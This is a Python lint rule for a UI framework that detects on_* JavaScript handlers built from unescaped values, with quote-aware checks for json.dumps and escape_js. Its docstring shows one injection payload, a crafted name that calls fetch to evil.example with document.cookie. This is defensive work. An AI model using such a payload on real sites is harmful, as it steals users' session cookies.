"""Rule: a JavaScript ``on_*`` handler built from a value, unescaped.

``on_click="…"`` is JavaScript the developer writes, by design — the
browser's own ``onclick``, kept as the escape hatch (a string given to a
PROP is data, a string given to an ``on_*`` handler is code). The danger
is not the hatch, it is pasting a
VALUE into it::

    ui.button("Saluer", on_click=f"alert('Bonjour {eleve.nom}')")

A pupil named ``O'Brien`` closes the string — the button stops working —
and a name typed as ``'); fetch('https://evil.example?c=' + document.cookie); ('``
runs. The value becomes code, exactly as a value pasted into SQL.

The fix keeps the hatch : the value goes in as a JS string literal,
which ``json.dumps`` writes (quotes and backslashes escaped)::

    ui.button("Saluer", on_click=f"alert('Bonjour ' + {json.dumps(eleve.nom)})")

**Where the value lands decides what makes it safe.** ``json.dumps``
writes its own double quotes and leaves ``'`` alone: OUTSIDE a JS string
it is a literal, INSIDE ``'…'`` its quotes are text and an apostrophe
closes the string — ``f"alert('Bonjour {json.dumps(nom)}')"`` is exactly
as injectable as the bare value, and it is the edit that silences a rule
judging the call's name. ``escape_js`` is the reverse: it escapes the
quotes of a string it sits in, and writes none. So the rule follows the
quotes of the constant parts, piece by piece, and judges each value where
it lands.

Reported : an ``on_*`` keyword whose value is an f-string, a ``+``
concatenation, a ``.format()`` or a ``%`` that brings in something other
than a literal, an ``int(…)``, a module CONSTANT, a framework path
(``binding_path()``, ``path_of(…)``), a client-state action
(``state.x.set(…)``, which serializes its value), ``json.dumps(…)``
outside a JS string or ``escape_js(…)`` inside a ``'…'`` / ``"…"`` one.
The value may be a name bound to such a string, or the call of a function
of the module returning one: the strings it is built from are judged.

A name counts as safe where it lands when every assignment of it in the
module is — a script built from safe parts included: the framework writes ``open_expr = binding.binding_path() if
bound else "open"`` once, then pastes ``open_expr`` into its handlers. A
``x if c else y`` is safe when both branches are. A parameter, or a name
also assigned a value read from elsewhere, stays reported.
"""

from __future__ import annotations

import ast
import re
from string import Formatter

from bretzel.lint.corpus import Module
from bretzel.lint.report import Finding
from bretzel.lint.rules._app_calls import bindings

RULE = "interpolated-handler-script"

#: Calls whose result is safe wherever it lands in JavaScript : a number,
#: a path the framework built, or a client-state action it serialized
#: (``state.x.set(v)`` writes ``v`` as a JS literal itself).
_SAFE_ANYWHERE = frozenset({"int", "float", "binding_path", "path_of", "serialize_path",
                            "set", "toggle", "increment", "decrement", "push", "clear"})
#: ``json.dumps`` writes a whole literal, quotes included: safe OUTSIDE one.
_SAFE_OUTSIDE = frozenset({"dumps"})
#: ``escape_js`` escapes for a ``'…'`` or ``"…"`` it sits in and writes no
#: quote: safe INSIDE one — not a template literal, whose backtick and
#: ``${`` it leaves as they are.
_SAFE_INSIDE = frozenset({"escape_js"})
_ESCAPED_QUOTES = ("'", '"')
_QUOTES = "'\"`"
#: A module CONSTANT (``SHEET``, ``_PANEL``): written in the code, not
#: read from a person.
_CONSTANT = re.compile(r"_?[A-Z][A-Z0-9_]*")
#: A ``%`` conversion, and the ones that only ever write a number.
_PERCENT = re.compile(r"%(?:\((\w+)\))?[#0\- +]*(?:\*|\d+)?(?:\.(?:\*|\d+))?[hlL]?(.)")
_NUMERIC = frozenset("diouxXeEfFgG")

type Piece = str | ast.expr
type Bound = dict[str, list[ast.expr | None]]


def _call_name(node: ast.AST) -> str | None:
    if isinstance(node, ast.Call):
        return getattr(node.func, "id", None) or getattr(node.func, "attr", None)
    return None


def _safe(node: ast.expr, bound: Bound, quote: str | None,
          seen: frozenset[str] = frozenset()) -> bool:
    """Is ``node`` safe where it lands — ``quote`` is the JS string it sits
    in (a quote or a backtick), ``None`` outside one?"""
    if isinstance(node, ast.Constant):
        return True
    if isinstance(node, ast.Name):
        if _CONSTANT.fullmatch(node.id):
            return True
        values = bound.get(node.id)
        if not values or node.id in seen:
            return False
        return all(v is not None and _safe(v, bound, quote, seen | {node.id}) for v in values)
    if isinstance(node, ast.IfExp):
        return _safe(node.body, bound, quote, seen) and _safe(node.orelse, bound, quote, seen)
    pieces = _pieces(node)
    if pieces is not None:  # a script built from safe parts is code the author wrote
        return not _unsafe_parts(pieces, bound, seen)
    name = _call_name(node)
    return (name in _SAFE_ANYWHERE
            or (name in _SAFE_OUTSIDE and quote is None)
            or (name in _SAFE_INSIDE and quote in _ESCAPED_QUOTES))


def _percent(template: str, right: ast.expr) -> list[Piece]:
    """``"go('%s')" % x`` as pieces; a numeric conversion writes a number."""
    named = ({k.value: v for k, v in zip(right.keys, right.values, strict=True)
              if isinstance(k, ast.Constant)} if isinstance(right, ast.Dict) else {})
    positional = iter(right.elts if isinstance(right, ast.Tuple) else [right])
    pieces: list[Piece] = []
    end = 0
    for match in _PERCENT.finditer(template):
        pieces.append(template[end:match.start()])
        end = match.end()
        key, kind = match.groups()
        if kind == "%":
            pieces.append("%")
        elif kind in _NUMERIC:
            pieces.append(ast.Constant(0))
        else:
            pieces.append(named.get(key, right) if key else next(positional, right))
    pieces.append(template[end:])
    return pieces


def _format(template: str, call: ast.Call) -> list[Piece]:
    """``"go('{}')".format(x)`` as pieces."""
    keywords = {k.arg: k.value for k in call.keywords if k.arg}
    try:
        parsed = list(Formatter().parse(template))
    except ValueError:
        return [template, *call.args, *keywords.values()]
    auto = iter(call.args)
    pieces: list[Piece] = []
    for text, field, _spec, _conversion in parsed:
        pieces.append(text)
        if field is None:
            continue
        head = re.split(r"[.\[]", field, maxsplit=1)[0]
        if head == "":
            pieces.append(next(auto, ast.Constant(0)))
        elif head.isdigit():
            index = int(head)
            pieces.append(call.args[index] if index < len(call.args) else ast.Constant(0))
        else:
            pieces.append(keywords.get(head, ast.Constant(0)))
    return pieces


def _pieces(node: ast.expr) -> list[Piece] | None:
    """A built string as its constant text and the values pasted into it —
    ``None`` for anything that is not one."""
    if isinstance(node, ast.Constant):
        return [node.value] if isinstance(node.value, str) else None
    if isinstance(node, ast.JoinedStr):
        return [part.value if isinstance(part, ast.FormattedValue)
                else str(part.value)  # type: ignore[attr-defined]
                for part in node.values]
    if isinstance(node, ast.BinOp) and isinstance(node.op, ast.Add):
        left, right = _pieces(node.left), _pieces(node.right)
        if left is None and right is None:
            return None  # not a string being built
        return [*(left if left is not None else [node.left]),
                *(right if right is not None else [node.right])]
    if (isinstance(node, ast.BinOp) and isinstance(node.op, ast.Mod)
            and isinstance(node.left, ast.Constant) and isinstance(node.left.value, str)):
        return _percent(node.left.value, node.right)
    if (isinstance(node, ast.Call) and _call_name(node) == "format"
            and isinstance(node.func, ast.Attribute)
            and isinstance(node.func.value, ast.Constant)
            and isinstance(node.func.value.value, str)):
        return _format(node.func.value.value, node)
    return None


def _unsafe_parts(pieces: list[Piece], bound: Bound,
                  seen: frozenset[str] = frozenset()) -> list[ast.expr]:
    """The values pasted unescaped for where they land: the quotes of the
    constant text are followed across the pieces."""
    quote: str | None = None
    found: list[ast.expr] = []
    for piece in pieces:
        if not isinstance(piece, str):
            if not _safe(piece, bound, quote, seen):
                found.append(piece)
            continue
        escaped = False
        for char in piece:
            if escaped:
                escaped = False
            elif quote is not None and char == "\\":
                escaped = True
            elif quote is None and char in _QUOTES:
                quote = char
            elif char == quote:
                quote = None
    return found


def _built_strings(value: ast.expr, bound: Bound, functions: dict[str, ast.AST]
                   ) -> list[list[Piece]]:
    """The built strings an ``on_*`` value stands for: itself, what a name
    is bound to, what a function of the module called here returns."""
    pieces = _pieces(value)
    if pieces is not None:
        return [pieces]
    if isinstance(value, ast.Name):
        return [p for v in bound.get(value.id, [])
                if v is not None and (p := _pieces(v)) is not None]
    if (isinstance(value, ast.Call) and isinstance(value.func, ast.Name)
            and value.func.id in functions):
        return [p for node in ast.walk(functions[value.func.id])
                if isinstance(node, ast.Return) and node.value is not None
                and (p := _pieces(node.value)) is not None]
    return []


def check(module: Module) -> list[Finding]:
    findings: list[Finding] = []
    bound: Bound | None = None
    functions: dict[str, ast.AST] = {}
    for node in module.nodes:
        if not isinstance(node, ast.Call):
            continue
        for keyword in node.keywords:
            if not (keyword.arg and keyword.arg.startswith("on_")):
                continue
            if bound is None:
                bound = bindings(module.nodes)
                functions = {f.name: f for f in module.tree.body
                             if isinstance(f, (ast.FunctionDef, ast.AsyncFunctionDef))}
            parts = [part for pieces in _built_strings(keyword.value, bound, functions)
                     for part in _unsafe_parts(pieces, bound)]
            if not parts:
                continue
            shown = ", ".join(dict.fromkeys(ast.unparse(p) for p in parts))
            findings.append(
                Finding(
                    rule=RULE,
                    path=module.path,
                    line=keyword.value.lineno,
                    message=(
                        f"`{keyword.arg}=` builds JavaScript from a value ({shown}): "
                        "a quote in it breaks the handler, and a crafted one runs."
                    ),
                    hint=(
                        "Bring the value in as a JS string literal, outside any quotes: "
                        "f\"alert('Bonjour ' + {json.dumps(value)})\" — inside quotes "
                        "json.dumps does not protect, escape_js does. A number goes "
                        "through int(). Better still, a state action "
                        "(on_click=state.field.set(…)) or a Python handler."
                    ),
                )
            )
    return findings
